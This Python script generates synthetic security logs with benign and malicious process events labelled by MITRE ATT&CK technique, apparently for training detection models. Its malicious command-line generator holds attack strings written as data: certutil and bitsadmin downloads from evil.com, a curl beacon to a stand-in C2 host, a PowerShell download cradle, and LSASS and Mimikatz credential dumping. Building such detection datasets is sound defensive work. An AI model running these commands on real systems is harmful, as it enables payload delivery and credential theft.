"""
Generate synthetic security logs for training and testing
Includes both benign and malicious patterns
"""
import pandas as pd
import numpy as np
from datetime import datetime, timedelta
import random
import base64
import hashlib

class SyntheticLogGenerator:
    def __init__(self, seed=42):
        np.random.seed(seed)
        random.seed(seed)

        self.benign_processes = [
            'chrome.exe', 'firefox.exe', 'explorer.exe', 'svchost.exe',
            'System', 'notepad.exe', 'code.exe', 'slack.exe', 'teams.exe'
        ]

        self.malicious_processes = [
            'powershell.exe', 'cmd.exe', 'wmic.exe', 'certutil.exe',
            'mshta.exe', 'rundll32.exe', 'regsvr32.exe', 'bitsadmin.exe'
        ]

        self.users = ['alice', 'bob', 'charlie', 'david', 'eve', 'SYSTEM', 'admin']

        self.attack_techniques = {
            'T1059.001': 'PowerShell Command Execution',
            'T1003': 'Credential Dumping',
            'T1055': 'Process Injection',
            'T1071': 'C2 Beaconing',
            'T1053': 'Scheduled Task',
            'T1027': 'Obfuscated Files',
            'T1105': 'Ingress Tool Transfer',
            'T1086': 'PowerShell Execution'
        }

    def generate_benign_events(self, n_events=1000, start_time=None):
        """Generate benign security events"""
        if start_time is None:
            start_time = datetime.now() - timedelta(days=7)

        events = []
        for i in range(n_events):
            # Random time within business hours mostly
            hour = np.random.choice(range(24), p=self._business_hour_distribution())
            timestamp = start_time + timedelta(
                hours=np.random.randint(0, 168),  # 7 days
                minutes=np.random.randint(0, 60),
                seconds=np.random.randint(0, 60)
            )
            timestamp = timestamp.replace(hour=hour)

            process = np.random.choice(self.benign_processes, p=[0.25, 0.15, 0.2, 0.15, 0.05, 0.05, 0.05, 0.05, 0.05])
            user = np.random.choice(self.users[:5])  # Exclude SYSTEM and admin for benign

            event = {
                'timestamp': timestamp,
                'event_type': 'process_creation',
                'process_name': process,
                'parent_process': 'explorer.exe' if process != 'System' else 'System',
                'command_line': self._generate_benign_cmdline(process),
                'user': user,
                'src_ip': f'10.0.{np.random.randint(1, 255)}.{np.random.randint(1, 255)}',
                'dst_ip': self._generate_benign_dst_ip(),
                'dst_port': np.random.choice([80, 443, 53, 22, 3389]),
                'bytes_sent': np.random.randint(100, 10000),
                'bytes_recv': np.random.randint(100, 50000),
                'is_malicious': 0,
                'technique': None
            }
            events.append(event)

        return pd.DataFrame(events)

    def generate_malicious_events(self, n_events=100, start_time=None):
        """Generate malicious security events based on MITRE ATT&CK"""
        if start_time is None:
            start_time = datetime.now() - timedelta(days=7)

        events = []
        for i in range(n_events):
            # Attacks often happen outside business hours
            hour = np.random.choice(range(24), p=self._attack_hour_distribution())
            timestamp = start_time + timedelta(
                hours=np.random.randint(0, 168),
                minutes=np.random.randint(0, 60),
                seconds=np.random.randint(0, 60)
            )
            timestamp = timestamp.replace(hour=hour)

            technique = np.random.choice(list(self.attack_techniques.keys()))
            process = np.random.choice(self.malicious_processes)

            event = {
                'timestamp': timestamp,
                'event_type': 'process_creation',
                'process_name': process,
                'parent_process': self._get_suspicious_parent(process),
                'command_line': self._generate_malicious_cmdline(process, technique),
                'user': np.random.choice(['admin', 'SYSTEM'] + self.users[:3]),
                'src_ip': f'10.0.{np.random.randint(1, 255)}.{np.random.randint(1, 255)}',
                'dst_ip': self._generate_malicious_dst_ip(),
                'dst_port': self._generate_malicious_port(),
                'bytes_sent': np.random.randint(1000, 100000),
                'bytes_recv': np.random.randint(500, 50000),
                'is_malicious': 1,
                'technique': technique
            }
            events.append(event)

        return pd.DataFrame(events)

    def _business_hour_distribution(self):
        """Probability distribution for business hours (9-5 peak)"""
        probs = np.array([0.01] * 24)
        probs[9:17] = 0.08  # Business hours
        probs[7:9] = 0.04   # Morning
        probs[17:20] = 0.04  # Evening
        return probs / probs.sum()

    def _attack_hour_distribution(self):
        """Attacks more common outside business hours"""
        probs = np.array([0.06] * 24)
        probs[9:17] = 0.02  # Less during business hours
        probs[0:6] = 0.08   # Late night
        return probs / probs.sum()

    def _generate_benign_cmdline(self, process):
        """Generate realistic benign command lines"""
        cmdlines = {
            'chrome.exe': [
                '--type=renderer --disable-gpu',
                '--new-window https://google.com',
                '--incognito'
            ],
            'powershell.exe': [
                'Get-Process',
                'Get-Service',
                'Get-ChildItem'
            ],
            'notepad.exe': ['document.txt', 'notes.txt'],
            'code.exe': ['--new-window', '--folder /home/user/project']
        }
        return np.random.choice(cmdlines.get(process, ['']))

    def _generate_malicious_cmdline(self, process, technique):
        """Generate malicious command lines based on technique"""
        if technique == 'T1059.001':  # PowerShell
            return random.choice([
                'powershell.exe -enc ' + base64.b64encode(b'IEX (New-Object Net.WebClient).DownloadString').decode()[:50],
                'powershell.exe -w hidden -nop -c "IEX (..."',
                'powershell.exe Invoke-Mimikatz'
            ])
        elif technique == 'T1003':  # Credential Dumping
            return random.choice([
                'rundll32.exe C:\\windows\\system32\\comsvcs.dll MiniDump',
                'procdump.exe -ma lsass.exe lsass.dmp',
                'powershell.exe Invoke-Mimikatz -DumpCreds'
            ])
        elif technique == 'T1071':  # C2 Beaconing
            return f'cmd.exe /c curl http://malicious-c2.com/beacon -d "data"'
        elif technique == 'T1105':  # Tool Transfer
            return random.choice([
                'certutil.exe -urlcache -split -f http://evil.com/payload.exe',
                'bitsadmin.exe /transfer evil http://evil.com/tool.exe C:\\temp\\tool.exe'
            ])
        else:
            return f'{process} /suspicious /flags'

    def _get_suspicious_parent(self, process):
        """Suspicious parent-child relationships"""
        suspicious_parents = {
            'powershell.exe': ['winword.exe', 'excel.exe', 'cmd.exe'],
            'cmd.exe': ['winword.exe', 'excel.exe'],
            'wmic.exe': ['powershell.exe', 'cmd.exe'],
        }
        return np.random.choice(suspicious_parents.get(process, ['explorer.exe']))

    def _generate_benign_dst_ip(self):
        """Generate benign destination IPs"""
        return random.choice([
            f'8.8.{np.random.randint(1, 255)}.{np.random.randint(1, 255)}',  # Google DNS
            f'1.1.{np.random.randint(1, 255)}.{np.random.randint(1, 255)}',  # Cloudflare
            f'192.168.{np.random.randint(1, 255)}.{np.random.randint(1, 255)}'  # Internal
        ])

    def _generate_malicious_dst_ip(self):
        """Generate suspicious external IPs"""
        return f'{np.random.randint(100, 200)}.{np.random.randint(1, 255)}.{np.random.randint(1, 255)}.{np.random.randint(1, 255)}'

    def _generate_malicious_port(self):
        """Suspicious ports"""
        return np.random.choice([4444, 8080, 1337, 31337, 8888, 9999, 6666])

    def generate_dataset(self, n_benign=10000, n_malicious=500, output_path=None):
        """Generate complete dataset with benign and malicious events"""
        print(f"Generating {n_benign} benign events...")
        benign = self.generate_benign_events(n_benign)

        print(f"Generating {n_malicious} malicious events...")
        malicious = self.generate_malicious_events(n_malicious)

        # Combine and shuffle
        df = pd.concat([benign, malicious], ignore_index=True)
        df = df.sort_values('timestamp').reset_index(drop=True)

        if output_path:
            df.to_parquet(output_path, index=False)
            print(f"Dataset saved to {output_path}")
            print(f"Total events: {len(df)}, Malicious: {df['is_malicious'].sum()} ({df['is_malicious'].mean()*100:.2f}%)")

        return df

if __name__ == "__main__":
    from pathlib import Path
    Path("data/raw").mkdir(parents=True, exist_ok=True)

    generator = SyntheticLogGenerator()
    df = generator.generate_dataset(
        n_benign=10000,
        n_malicious=500,
        output_path="data/raw/security_logs.parquet"
    )
    print("\nDataset sample:")
    print(df.head())
    print("\nMalicious events by technique:")
    print(df[df['is_malicious']==1]['technique'].value_counts())
